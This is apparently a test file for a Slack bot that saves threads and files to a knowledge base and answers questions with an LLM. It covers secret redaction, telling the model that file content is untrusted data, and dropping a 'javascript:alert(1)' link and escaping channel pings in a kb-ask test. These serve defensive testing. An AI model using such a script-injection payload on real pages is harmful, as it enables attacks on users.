    await createKbFiles().run(task(), scan.ctx);
    expect(scan.sent[0]!.text).toMatch(/couldn't save any.*no text found/s);
    expect(scan.docs).toHaveLength(0);

    for (const kind of ["dm", "private", "unknown"] as const) {
      const f = fakes({ kind, messages: [msg("100", [att("F1", "a.txt")])] });
      await createKbFiles().run(task(), f.ctx);
      expect(f.docs).toHaveLength(0);
      expect(f.sent).toHaveLength(1);
    }
    const off = fakes({ enabled: false });
    await createKbFiles().run(task(), off.ctx);
    expect(off.sent[0]!.text).toMatch(/turned off/);
  });

  it("re-indexing the same file reuses its id; Undo deletes every id", async () => {
    const f = fakes();
    const msgText = await createKbFiles().onAction!({ id: "undo", value: "a,b", actor: { id: "U9" }, channel: "C1" }, f.ctx);
    expect(f.onyx!.delete).toHaveBeenCalledTimes(2);
    expect(msgText).toContain("Removed 2 files");
    expect(fileDocId("F1")).toBe(fileDocId("F1"));
  });
});

describe("file summaries", () => {
  const fileSummary = JSON.stringify({
    description: "Subnet and IP record for the Denver SRE bare-metal hosts.",
    contents: ["Sheet BareMetal: one row per host; columns Role, Rack, Inband, Host-OS, Host-BMC"],
    key_facts: ["Compute6 Inband: 100.82.3.4", "Compute6 Host-BMC: 100.74.4.66 password=hunter2hunter2"],
    tags: ["network", "ip"],
  });
  const withSummary = (extra: Parameters<typeof fakes>[0] = {}) => {
    const f = fakes({
      messages: [msg("100", [att("F1", "ips.csv")], "Denver IP record for the SRE hosts <@U9>")],
      downloads: { F1: Buffer.from("Role,Inband\nCompute6,100.82.3.4") },
      llmReply: fileSummary,
      ...extra,
    });
    f.ctx.attachments.summarize = true;
    return f;
  };

  it("stores the summary as the first section, ahead of the file text, with the sharing message", async () => {
    const f = withSummary();
    await createKbFiles().run(task({ text: "save" }), f.ctx);
    const doc = f.docs[0]!;
    expect(doc.sections).toHaveLength(2);
    expect(doc.sections[0]!.text).toMatch(/^ips\.csv\nTEXT file shared by Ann/);
    expect(doc.sections[0]!.text).toContain("Summary: Subnet and IP record for the Denver SRE bare-metal hosts.");
    expect(doc.sections[0]!.text).toContain("Compute6 Inband: 100.82.3.4");
    expect(doc.sections[0]!.text).toContain('Shared with the message: "Denver IP record');
    expect(doc.sections[1]!.text).toContain("Role: Compute6 | Inband: 100.82.3.4");
    expect(doc.metadata).toMatchObject({ summarized: "true", tags: ["network", "ip"] });
    // secrets the model echoes are scrubbed, and the reply shows the description
    expect(JSON.stringify(doc)).not.toContain("hunter2hunter2");
    expect(f.sent[0]!.blocks![0].text.text).toContain("Subnet and IP record");
  });

  it("gives the model the file as untrusted data and the message as context", async () => {
    const f = withSummary();
    await createKbFiles().run(task({ text: "save" }), f.ctx);
    const [system, user] = vi.mocked(f.llm.chat).mock.calls[0]![0];
    expect(system!.content).toMatch(/untrusted DATA/);
    expect(user!.content).toContain("<message>\nDenver IP record");
    expect(user!.content).toMatch(/<file>\n\[Table\]\nColumns: Role \| Inband/);
  });

  it("still indexes the file from its own text when the summary fails", async () => {
    const f = withSummary({ llmReply: "not json" });
    await createKbFiles().run(task({ text: "save" }), f.ctx);
    expect(f.docs).toHaveLength(1);
    expect(f.docs[0]!.sections[0]!.text).toMatch(/^ips\.csv\nTEXT file shared by Ann/);
    expect(f.docs[0]!.sections[0]!.text).toContain("Role: Compute6 | Inband: 100.82.3.4");
    expect(f.docs[0]!.metadata.summarized).toBe("false");
  });

  it("lists each file's description on the thread entry", async () => {
    const f = withSummary({ messages: [msg("100", [att("F1", "ips.csv")], "checkout is 502ing again, error rate high"), msg("101", [], "fixed by flush"), msg("102", [], "<t>")] });
    // the same fake LLM answers both calls, so give it a reply valid for the thread summary and the file summary
    const both = {
      ...JSON.parse(fileSummary),
      title: "Checkout 502s",
      type: "incident",
      summary: "502s.",
      problem: "p",
      root_cause: "cache",
      resolution: "warm",
      follow_ups: [],
      services: [],
      confidence: "high",
    };
    vi.mocked(f.llm.chat).mockResolvedValue({ text: JSON.stringify(both), usage: { promptTokens: 1, completionTokens: 1 } });
    await createKbCollect().run(task({ text: "record" }), f.ctx);
    const thread = f.docs.find((d) => d.id.startsWith("moose-slack"))!;
    expect(thread.sections.at(-1)!.text).toContain("- ips.csv: Subnet and IP record for the Denver SRE bare-metal hosts.");
  });

  it("samples a long file across its whole length within the budget", () => {
    const secs = Array.from({ length: 20 }, (_, i) => ({ title: `p${i}`, text: "x".repeat(1000) }));
    const { picked, total } = sampleSections(secs, 5000);
    expect(total).toBe(20);
    expect(picked[0]!.title).toBe("p0");
    expect(picked.length).toBeLessThanOrEqual(5);
    expect(picked.at(-1)!.title).not.toBe("p4"); // reaches beyond the head of the file
    expect(picked.map((s) => s.title)).toEqual([...picked.map((s) => s.title)].sort((a, b) => Number(a.slice(1)) - Number(b.slice(1))));
    expect(sampleSections(secs, 1e9).picked).toHaveLength(20);
  });
});

describe("kb-collect with attachments", () => {
  const summary = JSON.stringify({
    title: "Checkout 502s",
    type: "incident",
    summary: "502s.",
    problem: "p",
    root_cause: "cache",
    resolution: "warm",
    follow_ups: [],
    services: [],
    tags: [],
    confidence: "high",
  });

  it("indexes the thread's files, links them from the thread entry, and Undo removes all", async () => {
    const f = fakes({
      messages: [msg("100", [att("F1", "graph.txt")], "checkout is 502ing again, error rate high"), msg("101", [], "flushed redis, fixed it"), msg("102", [], "<trigger>")],
      downloads: { F1: Buffer.from("latency chart data") },
      llmReply: summary,
    });
    await createKbCollect().run(task({ text: "record the knowledge" }), f.ctx);
    expect(f.docs.map((d) => d.id)).toEqual([fileDocId("F1"), "moose-slack-C1-100"]);
    expect(f.docs[0]!.metadata.thread_doc).toBe("moose-slack-C1-100");
    const threadDoc = f.docs[1]!;
    expect(threadDoc.sections.some((s) => s.text.includes("graph.txt"))).toBe(true);
    const btn = f.sent[0]!.blocks!.at(-1).elements[0];
    expect(btn.value).toBe(`moose-slack-C1-100,${fileDocId("F1")}`);
  });

  it("still records the thread when a file fails to download or attachments are off", async () => {
    const msgs = [msg("100", [att("F1", "a.txt")], "checkout is 502ing again, error rate high"), msg("101", [], "fixed by flush"), msg("102", [], "<t>")];
    const bad = fakes({ messages: msgs, downloads: { F1: new SlackFileError("too large") }, llmReply: summary });
    await createKbCollect().run(task({ text: "record" }), bad.ctx);
    expect(bad.docs.map((d) => d.id)).toEqual(["moose-slack-C1-100"]);
    expect(bad.sent[0]!.blocks![0].text.text).toContain("a.txt: skipped, too large");

    const off = fakes({ messages: msgs, enabled: false, llmReply: summary });
    await createKbCollect().run(task({ text: "record" }), off.ctx);
    expect(off.slack.download).not.toHaveBeenCalled();
    expect(off.docs).toHaveLength(1);
  });
});

describe("knowledge skills: secrets", () => {
  const canary = `glpat-${"c4n4".repeat(6)}`;
  const summary = JSON.stringify({ title: "T", type: "incident", summary: "s", problem: "p", root_cause: "c", resolution: "r", follow_ups: [], services: [], tags: [], confidence: "high" });

  it("kb-collect keeps a secret of the request, a person's message and a bot's from the model and the knowledge base", async () => {
    const f = fakes({
      messages: [msg("100", [], `error: the token is ${canary}`), { ...msg("101", [], `ALERT ${canary} is firing`), userName: "alerts", bot: true }, msg("102", [], "<trigger>")],
      llmReply: JSON.stringify({ ...JSON.parse(summary), evidence: [1] }),
    });
    await createKbCollect().run(task({ text: `record this ${canary}` }), f.ctx);
    expect(f.docs.length).toBeGreaterThan(0);
    const out = JSON.stringify([vi.mocked(f.llm.chat).mock.calls, f.docs]);
    expect(out).toContain("the token is [REDACTED]");
    expect(JSON.stringify(f.docs)).toContain("the token is [REDACTED]");
    expect(out).toContain("ALERT [REDACTED] is firing");
    expect(out).toContain("record this [REDACTED]");
    expect(out).not.toContain(canary);
  });

  it("kb-files keeps a secret of the message that came with a file out of the entry", async () => {
    const f = fakes({ messages: [msg("100", [att("F1", "graph.txt")], `see ${canary}`), msg("102", [], "<trigger>")], downloads: { F1: Buffer.from("latency chart data") } });
    f.ctx.attachments.summarize = true;
    await createKbFiles().run(task(), f.ctx);
    expect(f.docs).toHaveLength(1);
    const out = JSON.stringify([vi.mocked(f.llm.chat).mock.calls, f.docs]);
    expect(out).toContain("see [REDACTED]");
    expect(out).not.toContain(canary);
  });
});

describe("kb-ask", () => {
  const hits: OnyxSearchResult[] = [
    { title: "Q3 report.pdf", content: "Churn was 4.2% in Q3.", link: "https://slack.test/files/F1" },
    { title: "Checkout 502s", content: "Cold cache overloaded the DB.", link: "javascript:alert(1)" },
  ];

  it("answers from retrieved sections with a cited source list", async () => {
    const f = fakes({ hits, llmReply: "Churn was **4.2%** in Q3 [1]." });
    await createKbAsk().run(task({ text: "what does the Q3 report say about churn? password=hunter2hunter2" }), f.ctx);

    expect(f.onyx!.search).toHaveBeenCalledWith("what does the Q3 report say about churn? password=[REDACTED]", 8);
    const sentToLlm = JSON.stringify(vi.mocked(f.llm.chat).mock.calls[0]![0]);
    expect(sentToLlm).toContain("Churn was 4.2% in Q3.");
    expect(sentToLlm).not.toContain("hunter2hunter2");
    const [answer, sources] = f.sent[0]!.blocks!;
    expect(answer.text.text).toBe("Churn was *4.2%* in Q3 [1].");
    expect(sources.elements[0].text).toBe("Sources: [1] <https://slack.test/files/F1|Q3 report.pdf>");
  });

  it("never lets document or model text ping people, and drops non-http links", async () => {
    const f = fakes({ hits, llmReply: "<!channel> see <@U123> [2]" });
    await createKbAsk().run(task({ text: "q" }), f.ctx);
    const [answer, sources] = f.sent[0]!.blocks!;
    expect(answer.text.text).toBe("&lt;!channel&gt; see &lt;@U123&gt; [2]");
    expect(sources.elements[0].text).toBe("Sources: [2] Checkout 502s");
  });

  it("treats sources as data and does not call the LLM when nothing matches", async () => {
    const f = fakes({ hits: [] });
    await createKbAsk().run(task({ text: "anything about X?" }), f.ctx);
    expect(f.llm.chat).not.toHaveBeenCalled();
    expect(f.sent[0]!.text).toMatch(/couldn't find anything/);
  });

  it("handles an empty question, missing Onyx and an empty model answer", async () => {
    const f = fakes({ hits, llmReply: "  " });
    await createKbAsk().run(task({ text: "  " }), f.ctx);
    expect(f.sent[0]!.text).toMatch(/What would you like to know/);
    await createKbAsk().run(task({ text: "q" }), f.ctx);
    expect(f.sent[1]!.text).toMatch(/couldn't put an answer together/);
    f.ctx.onyx = undefined;
    await createKbAsk().run(task({ text: "q" }), f.ctx);
    expect(f.sent[2]!.text).toMatch(/not configured/);
  });

  it("tells the user why a search failed instead of a generic error", async () => {
    const cases: [number | undefined, RegExp][] = [
      [403, /READ_SEARCH/],
      [401, /READ_SEARCH/],
      [404, /searchPath/],
      [422, /rejected the search/],
      [500, /LLM provider/],
      [undefined, /in time/],
    ];
    for (const [status, re] of cases) {
      const f = fakes();
      vi.mocked(f.onyx.search).mockRejectedValue(new OnyxError(`Onyx returned ${status}: secret-detail`, status));
      await createKbAsk().run(task({ text: "q" }), f.ctx);
      expect(f.sent[0]!.text).toMatch(re);
      expect(f.sent[0]!.text).not.toContain("secret-detail");
      expect(f.llm.chat).not.toHaveBeenCalled();
    }
    // anything that is not an Onyx error is a bug and still reaches the generic handler
    const g = fakes();
    vi.mocked(g.onyx.search).mockRejectedValue(new Error("boom"));
    await expect(createKbAsk().run(task({ text: "q" }), g.ctx)).rejects.toThrow("boom");
    expect(searchFailure(new Error("x"))).toMatch(/in time/);
  });

  it("fits sources into the budget, best first", () => {
    const many = [1, 2, 3].map((n) => ({ title: `t${n}`, content: "x".repeat(4000) }));
    expect(pickSources(many, 9000).map((s) => s.n)).toEqual([1, 2]);
    expect(pickSources(many, 10).map((s) => s.n)).toEqual([1]); // always keep the top hit
    expect(toMrkdwn("# Title\n- a\n**b**")).toBe("*Title*\n• a\n*b*");
  });
});

describe("router", () => {
  it("offers all three skills to the LLM router", async () => {
    const chat = vi.fn(async () => ({ text: JSON.stringify({ route: "kb-ask" }), usage: { promptTokens: 1, completionTokens: 1 } }));
    const f = fakes({ hits: [{ title: "T", content: "c" }], llmReply: "ok [1]" });
    const router = routerFor({
      botName: "moose",
      notifier: f.ctx.notifier,
      llm: { chat },
      log,
      context: () => f.ctx,
      skills: [createKbCollect(), createKbFiles(), createKbAsk()],
    });
    await router.handle(task({ text: "what does the report say?", thread: undefined }));
    const system = (chat.mock.calls[0] as unknown as [{ content: string }[]])[0][0]!.content;
    expect(system).toMatch(/- kb-collect:/);
    expect(system).toMatch(/- kb-files:/);
    expect(system).toMatch(/- kb-ask:/);
    expect(f.sent[0]!.text).toBe("ok [1]");
    await router.handleAction("kb-files:undo", "a", { id: "U1" }, "C1");
    expect(f.onyx!.delete).toHaveBeenCalledWith("a");
  });

  // The model's choice itself is not testable here; these pin what it is told.
  const promptFor = async (skills: ReturnType<typeof createKbAsk>[]) => {
    const chat = vi.fn(async () => ({ text: JSON.stringify({ route: "none" }), usage: { promptTokens: 1, completionTokens: 1 } }));
    const f = fakes();
    await routerFor({ botName: "moose", notifier: f.ctx.notifier, llm: { chat }, log, context: () => f.ctx, skills }).handle(
      task({ text: "what's the max bandwidth supported by NVIDIA SN5600 Ethernet switch", thread: undefined }),
    );
    return (chat.mock.calls[0] as unknown as [{ content: string }[]])[0][0]!.content;
  };

  it("sends questions no other skill claims to the default-for-questions skill, not to 'none'", async () => {
    const system = await promptFor([createKbCollect(), createKbFiles(), createKbAsk()]);
    expect(system).toMatch(/question or request for information that no other route handles goes to kb-ask\./);
    expect(system).toMatch(/Use "none" only for greetings, small talk/);
    expect(system).toMatch(/even when the KB is not mentioned/); // the skill description says so too
  });

  it("adds no such rule when no skill is the default (the router keeps its old behavior)", async () => {
    const system = await promptFor([createKbCollect(), createKbFiles()]);
    expect(system).not.toMatch(/no other route handles/);
    expect(system).toMatch(/or "none" if no route clearly applies/);
  });

  it("tells the router when the message itself carries files", async () => {
    const chat = vi.fn(async () => ({ text: JSON.stringify({ route: "none" }), usage: { promptTokens: 1, completionTokens: 1 } }));
    const f = fakes();
    const router = routerFor({ botName: "moose", notifier: f.ctx.notifier, llm: { chat }, log, context: () => f.ctx, skills: [createKbCollect(), createKbFiles()] });
    await router.handle(task({ text: "save the file", thread: undefined, files: 1 }));
    await router.handle(task({ text: "save the file", thread: undefined }));
    const system = (i: number) => (chat.mock.calls[i] as unknown as [{ content: string }[]])[0][0]!.content;
    expect(system(0)).toMatch(/top level of a channel, not in a thread; 1 file was uploaded with this message/);
    expect(system(1)).not.toMatch(/uploaded/);
  });

  it("counts the thread's files when the mention is a reply without its own upload", async () => {
    const chat = vi.fn(async () => ({ text: JSON.stringify({ route: "none" }), usage: { promptTokens: 1, completionTokens: 1 } }));
    const f = fakes({ messages: [msg("100", [att("F1", "spec.pdf")]), msg("102", [], "@moose save the file")] });
    const router = routerFor({ botName: "moose", notifier: f.ctx.notifier, llm: { chat }, log, context: () => f.ctx, skills: [createKbCollect(), createKbFiles()] });
    await router.handle(task({ text: "save the file" }));
    const system = (chat.mock.calls[0] as unknown as [{ content: string }[]])[0][0]!.content;
    expect(system).toMatch(/inside a thread; 1 file was shared in this thread/);
    expect(f.slack.thread).toHaveBeenCalledWith("C1", "100");

    // A Slack failure here must not block routing.
    (f.slack.thread as ReturnType<typeof vi.fn>).mockRejectedValueOnce(new Error("ratelimited"));
    await router.handle(task({ text: "save the file" }));
    expect(chat).toHaveBeenCalledTimes(2);
  });

  it("still answers a 'none' decision with the help text", async () => {
    const chat = vi.fn(async () => ({ text: JSON.stringify({ route: "none" }), usage: { promptTokens: 1, completionTokens: 1 } }));
    const f = fakes();
    await routerFor({ botName: "moose", notifier: f.ctx.notifier, llm: { chat }, log, context: () => f.ctx, skills: [createKbAsk()] }).handle(task({ text: "thanks!", thread: undefined }));
    expect(f.sent[0]!.text).toMatch(/not sure what you need/);
  });
});

describe("a refused write partway", () => {
  const refused = () => new WriteRefused("stopped: writes, everything");
  const summary = JSON.stringify({ title: "t", type: "incident", summary: "s", problem: "p", root_cause: "c", resolution: "r", follow_ups: [], services: [], tags: [], confidence: "high" });
  const thread = [msg("100", [att("F1", "a.txt"), att("F2", "b.txt"), att("F3", "c.txt")], "checkout is failing"), msg("101", [], "fixed by flush"), msg("102", [], "<t>")];
  const downloads = { F1: Buffer.from("one"), F2: Buffer.from("two"), F3: Buffer.from("three") };
  const make = (refuseFrom: number) => {
    const f = fakes({ messages: thread, downloads, llmReply: summary });
    f.ctx.attachments.maxFiles = 5;
    let n = 0;
    vi.mocked(f.onyx!.upsert).mockImplementation(async (d) => {
      if (++n >= refuseFrom) throw refused();
      f.docs.push(d);
      return { alreadyExisted: false };
    });
    return f;
  };
  const undo = (f: ReturnType<typeof make>) => f.sent[0]!.blocks!.at(-1).elements[0].value;

  it("kb-files reports what was saved, with its Undo, and what was not", async () => {
    const f = make(2);
    await createKbFiles().run(task(), f.ctx);
    const text = f.sent[0]!.blocks![0].text.text as string;
    expect(text).toContain("Saved 1 file");
    expect(text).toContain("b.txt: skipped, I did not write that");
    expect(text).toContain("c.txt: skipped, I did not write that");
    expect(undo(f)).toBe(fileDocId("F1"));
    expect(f.onyx!.upsert).toHaveBeenCalledTimes(2);
  });

  it("kb-collect still warns that a private channel's files are visible", async () => {
    const f = make(2);
    f.ctx.allowPrivateChannels = true;
    vi.mocked(f.ctx.slack.channel).mockResolvedValue({ id: "C1", name: "ops", kind: "private" });
    await createKbCollect().run(task({ text: "record" }), f.ctx);
    expect(f.sent[0]!.blocks![0].text.text).toContain("visible to everyone who can search");
  });

  it("kb-collect offers Undo for the files when the summary is refused", async () => {
    const f = make(2);
    await createKbCollect().run(task({ text: "record" }), f.ctx);
    expect(f.sent[0]!.text).toContain("The thread summary is not saved");
    expect(f.sent[0]!.blocks![0].text.text).toContain("a.txt");
    expect(f.sent[0]!.blocks!.at(-1).elements[0]).toMatchObject({ action_id: "kb-collect:undo", value: fileDocId("F1") });
  });

  it("tells what is in already, with its Undo, when a person cancels partway; nothing when nothing is", async () => {
    const cancelledFrom = (n: number) => {
      const f = make(99);
      let calls = 0;
      vi.mocked(f.onyx.upsert).mockImplementation(async () => {
        if (++calls >= n) throw new Withdrawn("cancelled");
        return { alreadyExisted: false };
      });
      return f;
    };
    const files = cancelledFrom(2);
    await createKbFiles().run(task({ text: "save the files" }), files.ctx);
    expect(JSON.stringify(files.sent[0]!.blocks)).toContain("a.txt");
    expect(JSON.stringify(files.sent[0]!.blocks)).toContain("cancelled");
    expect(undo(files as never)).toBe(fileDocId("F1"));
    const collect = cancelledFrom(2);
    await createKbCollect().run(task({ text: "record" }), collect.ctx);
    expect(collect.sent[0]!.text).toContain("Cancelled. The thread summary is not saved");
    expect(undo(collect as never)).toBe(fileDocId("F1"));
    for (const skill of [createKbFiles(), createKbCollect()]) {
      const none = cancelledFrom(1);
      await expect(skill.run(task({ text: "record" }), none.ctx)).rejects.toThrow(Withdrawn);
      expect(none.sent).toEqual([]);
    }
  });

  it("kb-collect lists in Undo the files saved before a passing refusal", async () => {
    const f = fakes({ messages: thread, downloads, llmReply: summary });
    f.ctx.attachments.maxFiles = 5;
    let n = 0;
    vi.mocked(f.onyx!.upsert).mockImplementation(async () => {
      if (++n === 3) throw refused();
      return { alreadyExisted: false };
    });
    await createKbCollect().run(task({ text: "record" }), f.ctx);
    expect(undo(f as never)).toBe(["moose-slack-C1-100", fileDocId("F1"), fileDocId("F2")].join(","));
  });

  it("Undo says how far it got, and a second click passes what is gone", async () => {
    const f = fakes();
    const click = () => createKbFiles().onAction!({ id: "undo", value: "a,b,c", actor: { id: "U9" }, channel: "C1" }, f.ctx);
    vi.mocked(f.onyx!.delete).mockResolvedValueOnce().mockRejectedValueOnce(refused());
    await expect(click()).rejects.toThrow("I removed 1 of 3 entries");
    // The cause survives the rethrow: an unreadable control store stays an error.
    vi.mocked(f.onyx!.delete)
      .mockResolvedValueOnce()
      .mockRejectedValueOnce(new WriteRefused("I cannot check", undefined, "unavailable"));
    await expect(click()).rejects.toMatchObject({ by: "unavailable" });
    vi.mocked(f.onyx!.delete).mockRejectedValueOnce(new OnyxError("gone", 404));
    const second = await click();
    expect(second).toContain("Removed 2 files");
    expect(second).toContain("1 could not be found");
    // Nothing removed: a wrong route also answers 404, so no success and the button stays.
    vi.mocked(f.onyx!.delete).mockRejectedValue(new OnyxError("no route", 404));
    await expect(click()).rejects.toThrow("no route");
    vi.mocked(f.onyx!.delete).mockReset();
    vi.mocked(f.onyx!.delete).mockRejectedValueOnce(refused());
    await expect(click()).rejects.toThrow("I did not write that");
  });
});
